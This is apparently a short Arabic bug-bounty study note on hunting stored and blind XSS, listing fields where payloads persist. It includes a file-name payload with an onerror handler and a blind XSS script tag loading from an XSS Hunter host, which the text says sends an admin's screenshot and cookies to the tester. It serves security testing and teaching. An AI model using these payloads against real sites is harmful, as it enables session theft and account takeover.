> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[08-client-side-vulnerabilities/README|💻 ثغرات جانب العميل]] / [[08-client-side-vulnerabilities/01-xss/README|📁 01-xss]]

---

# 💾 منهجية اكتشاف XSS المخزن (Stored XSS)

> **المرحلة**: 08.1 | **الخطورة**: High / Critical | **متوسط المكافأة**: $1,500 - $6,000

---

## ⚡ أين تبحث عن Stored XSS؟
في أي مكان يُحفظ فيه النص في قاعدة البيانات ويُعرض للمستخدمين الآخرين أو للمسؤول (Admin):
- حقول الاسم واسم المستخدم (First Name, Last Name)
- العناوين وبيانات الشحن
- التعليقات والتقييمات
- تذاكر الدعم الفني (Support Tickets) -> **Blind XSS** تصيب موظف الدعم أو المسؤول!
- أسماء الملفات المرفوعة (File Names): سمِّ الملف `"><img src=x onerror=alert(1)>.png`

---

## 🚀 سلاح صيد الـ Blind XSS:
استخدم منصة **XSS Hunter** أو Burp Collaborator:
```html
"><script src=https://your-name.xss.ht></script>
```
عندما يفتح المسؤول التذكرة في لوحة التحكم بعد يومين، يستلم إيميلك لقطة شاشة للوحة التحكم مع كوكيز المسؤول!
